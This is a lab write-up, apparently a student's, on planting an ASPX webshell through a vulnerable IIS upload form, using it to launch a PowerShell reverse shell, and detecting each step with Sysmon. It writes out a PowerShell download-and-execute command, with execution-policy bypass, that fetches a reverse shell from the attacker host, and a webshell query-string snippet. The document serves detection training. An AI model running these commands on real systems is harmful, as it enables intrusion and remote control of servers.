# The Spiders Web - Deploying and Detecting Webshells and Backdoors

> In this lab, I will step into the role of a Threat Hunter tasked with detecting and analyzing malicious activity using Sysmon logs. The scenario centers around a compromised web server where an attacker uploads a WebShell and then leverages it to establish a PowerShell reverse shell. I will reconfigure Sysmon to improve visibility into process execution, file creation, and network connections, then correlate events to uncover attacker behaviors. This lab mimics real-world intrusion tactics and shows how defenders can use endpoint telemetry to identify signs of web exploitation, lateral movement preparation, and persistence mechanisms.

## Reconfiguring Sysmon to Monitor Process Execution + File Creation

Beginning this lab on the Threat Hunter Machine (DC01), I made sure that the **Process Creation** (Event ID 1) and **File Creation** (Event ID 11) events were in my sysmon config:

<img width="616" height="110" alt="image" src="https://github.com/user-attachments/assets/d63ec1b0-2a94-43d2-8c7a-767a1330e5f1" />

<img width="597" height="112" alt="image" src="https://github.com/user-attachments/assets/8167169e-0a88-451c-ab9f-7bab02aad582" />

To save and apply the new rules, I ran the following command:

<img width="871" height="303" alt="image" src="https://github.com/user-attachments/assets/d927b8da-d818-4579-a773-fab9a6536a5d" />

### Expectations and Hunting Tips

I expect to see logs with my newly edited configuration in the following ways:

* For Event ID 1, I will be able to see if the user starts **cmd.exe** or **powershell.exe**. As well as this, I will be able to see the full command line process argument (eg. **cmd.exe /c whoami**). Lastly, I will be able to spot the parent process.

* For Event ID 11, I will be able to see creation events for **.aspx** files (Webshells) when they are copied or dropped into **C:\inetpub\wwwroot**. As well as this, the full file path will be captured, as well as user context (eg. IUSR, Network Service, or attacker user).

For hunting purposes, I will be able to correlate these event types. A likely exploitation sequence is as such:

**Event ID 11:** WebShell file dropped by -> **Event ID 1:** Web server process (eg. **w3wp.exe) starts **cmd.exe** using that shell.

## Detecting WebShell Activity Using Sysmon

On the Threat Actor's Machine (Kali), I want to explore the available services running on the target (SRV02). I ran an nmap port scan against the SRV02 server with the following command:

<img width="718" height="184" alt="image" src="https://github.com/user-attachments/assets/0ad87570-696b-4fcf-812e-098d98482652" />

From this, an output file was created. I was able to find out that SVR02 is running an IIS server with a basic file upload center. I navigated the the below URL and was able to find the upload center:

<img width="724" height="275" alt="image" src="https://github.com/user-attachments/assets/e86a81ba-24d6-4d88-bd50-35120ed535fb" />

This upload center has a file upload vulnerability that I am going to try and take advantage of with an ASPX webshell >:)

I copied the given shell script to a new file called `shell.aspx`. The given WebShell is written in ASP.NET (C#), which allows an attacker to execute system commands via the browser by passing them as a query string parameter. It gives remote code execution (RCE) capability via HTTP(S), making it a simple but powerful backdoor if deployed on a web server.

I used the upload center to upload my shell file to the site. After uploading it, I ran a whoami command through it to test it like so:

<img width="404" height="122" alt="image" src="https://github.com/user-attachments/assets/762607e2-9ee1-4e2d-b1ad-88b0d25706d3" />

<img width="928" height="210" alt="image" src="https://github.com/user-attachments/assets/cb0cd5b8-aaf6-4f80-b70c-9792e44215de" />

It works! I am able to see that the web server is running with the user context of iis apppool\defaultapppool.

I used the webshell to run another command. I created a directory called `tools` that I could use to upload my tooling later:

<img width="1017" height="185" alt="image" src="https://github.com/user-attachments/assets/e20dbfc8-cdcd-4b45-b251-b69730230acf" />

Running dir against the file location:

<img width="958" height="428" alt="image" src="https://github.com/user-attachments/assets/69e82e3a-445a-458c-bd75-7f3e6c9e10d3" />

Time to check on my Sysmon results! I want to make sure that I can hunt the threat actor's activity. First, I checked to see the full path and name of the file created for the webshell:

<img width="618" height="352" alt="image" src="https://github.com/user-attachments/assets/1578450e-3a82-417f-bf8e-f4448cf58420" />

This command was executed by w3wp.exe, which is a worker process for IIS web requests, and is trusted:

<img width="809" height="398" alt="image" src="https://github.com/user-attachments/assets/f73c96ca-4809-4e46-9563-40a609d296df" />

The associated user with the file creation and process execution is the earlier found user, iis apppool\defaultapppool:

<img width="804" height="380" alt="image" src="https://github.com/user-attachments/assets/97d287c2-d975-4e63-9f5b-39081f4da860" />

An attacker could try to evade this detection by obfuscating the file uploaded, as well as the commands run, as I am able to monitor the run commands from Sysmon. The uploaded script can include variables to make the shell a bit more complicated, like the following:

In the webshell:

`string cmd = Request.QueryString["x"];`

In the search bar:

`http://target.com/shell.aspx?x=ipconfig`

## Detecting PowerShell Backdoor Using Sysmon

In this task, I will be using my webshell to download my first tooling, which is my reverse shell written in PowerShell. Downloading this and having it ready is crucial for the success of future labs.

I first modified my Sysmon configuration again to include the following and then updated the config:

<img width="973" height="137" alt="image" src="https://github.com/user-attachments/assets/a9624eb0-a5e2-4bc4-b25a-7c1f6b44f94c" />

<img width="657" height="99" alt="image" src="https://github.com/user-attachments/assets/c7b33037-9e38-43eb-a8bc-231bb5bdcd0f" />

Next, I made a file called `revshell.ps1` and added the given Reverse Shell code. The code I added will do the following:

1. Sends a prompt (PS> ) to the server
2. Waits for a command from the server
3. Executes that command locally
4. Sends the output back to the server
5. Repeats until the word exit is received

I started a listener on the attacker machine (Kali) and retrieved the reverse shell:

<img width="306" height="102" alt="image" src="https://github.com/user-attachments/assets/a8fad591-fd92-41a4-834f-ac6149c60ada" />

Then, I used my `shell.aspx` to retrieve the `revshell.ps1` using the following line in the URL:

`http: //10.2.10.22/upload/shell.aspx?cmd=powershell.exe%20-exec%20Bypass%20-noexit%20-C%20%22IEX%20(New-Object%20Net.WebClient).DownloadString(%27http://10.2.10.116/revshell.ps1%27)%22`

The command used without the URL syntax is the following:

powershell.exe -exec Bypass -noexit -C "IEX (New-Object Net.WebClient).DownloadString('http://192.168.56.50/revshell.ps1')"

This command runs powershell bypassing the execution policy and marks to not exit powershell after running. Next, it invokes a web request to download the string specified, which is from my Kali VM.

Running the URL gave me a shell on my Kali VM!

<img width="654" height="196" alt="image" src="https://github.com/user-attachments/assets/05d9c829-0a69-4236-bc0e-a0275defe6fc" />

Through this shell, I ran several commands:

<img width="659" height="462" alt="image" src="https://github.com/user-attachments/assets/3b51c807-a13a-4eff-a2f5-577a2b904c1f" />

Now, to the victim to check the logs!

I was able to find the user who initiated the initial PowerShell script:

<img width="758" height="496" alt="image" src="https://github.com/user-attachments/assets/55e85915-c439-4ba6-99a2-bbb663b36570" />

Then, I was able to find the process who opened the network connection to port 8080, `powershell.exe`:

<img width="623" height="488" alt="image" src="https://github.com/user-attachments/assets/b525ed49-68ea-4786-8a3a-67d292b24161" />

I was able to find the remote-executed commands:

<img width="601" height="276" alt="image" src="https://github.com/user-attachments/assets/8fef9eb4-17c6-4c0c-afa9-d56bf16373ba" />

<img width="620" height="455" alt="image" src="https://github.com/user-attachments/assets/cb1c902b-c44c-4557-9956-527f8976d930" />

I believe that the main artifact that points to this being a reverse shell is the downloading of the powershell script from IIS, as shown below:

<img width="726" height="87" alt="image" src="https://github.com/user-attachments/assets/5762dbe3-4957-4fb9-b352-3f804170635e" />

Lastly, this can be very easily detected and blocked with request blocking for the URL rewrite. If requests for file upload were blocked specifically for certain file types and destinations, this event would not have been able to occur.

## Reflection

I learned a lot this lab, especially from a threat hunter perspective. This lab reminds me a lot of my Web and Application Security I took, where we utilized webshells to gain access to more information. I enjoyed learning more about how to monitor this activity and how to potentially mitigate the risk in my own environment. One thing I struggled with this lab was getting the actual reverse shell working through the URL. After a while of troubleshooting, I realized the actual configuration for the reverse shell included an IP address that was defined in the lab, but did not translate to my environment. After fixing it to the correct IP address, everything worked fine! I placed a below screenshot of my error that pointed me to my solution:

<img width="1217" height="374" alt="image" src="https://github.com/user-attachments/assets/c08a1da1-e594-4c50-baa4-a8a149ba5ddd" />

**this concludes my work for this lab!**